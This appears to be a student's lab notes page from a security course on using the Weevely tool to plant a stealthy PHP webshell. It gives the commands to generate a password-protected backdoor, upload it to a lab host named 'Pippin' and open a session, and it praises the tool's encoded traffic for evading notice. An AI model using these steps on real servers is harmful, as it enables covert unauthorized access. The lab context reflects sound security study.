In this page, I detail my usage of using Weevely for a stealthy webshell.

# Notes
### Weevely usage notes
To initiate a Weeveky session, first you have to generate a PHP backdoor with the command syntax:
* ```weevely generate {PASSWORD} {FILE_PATH}```

Then you get the backdoor onto the target system, such as with ftp, and initate a Weevely session from the host system with the following command syntax:
* ```weevely {HTTP/s_ADDRESS_OF_HOST_TO_BACKDOOR} {PASSWORD_OF_BACKDOOR}```

#### Benefit of Weevely
Below shows the TCP stream of ```cat /etc/passwd``` using the simple-backdoor.php in Kali:  
![D1](https://user-images.githubusercontent.com/71083461/199260738-032e201b-5b9a-47cc-8b39-4c23475e6c1a.PNG)  

And below is the TCP stream of the same command but using Weevely:  
![D3](https://user-images.githubusercontent.com/71083461/199260865-6a2dbead-b122-445d-ae56-202d192fb7b8.PNG)  

As can be seen, Weevely's TCP is encoded. This encoding would allow an attacker to be stealthier.
### Example: Pippin
First on my Kali VM, I generated a PHP backdoor with the command:
* ```weevely generate supersecurepassword ./om.php```

Then I put that backdoor onto the target Pippin (see screenshot):  
![image](https://user-images.githubusercontent.com/71083461/199259094-44abc21d-a2b4-46fd-b1ad-6a2c6c967eca.png)  

With that set, I could access my PHP backdoor and start a Weevely session with the following command:
* ```weevely http://10.0.5.25/upload/om.php supersecurepassword```

Screenshot of a successful session:  
![D2](https://user-images.githubusercontent.com/71083461/199259422-cd7675ea-5f0a-4eb3-a165-e4d7eff2bc9f.PNG)

## Reflection
I had previously never thought about how stealthy I was being while doing assignments in this class. While it might not be a requirement moving forward, I will definitely pay attention to where I could be leaving a lighter footprint when doing assignments (such as using Weevely instead of simple-backdoor.php).

# Sources
https://www.kali.org/tools/weevely/#tool-documentation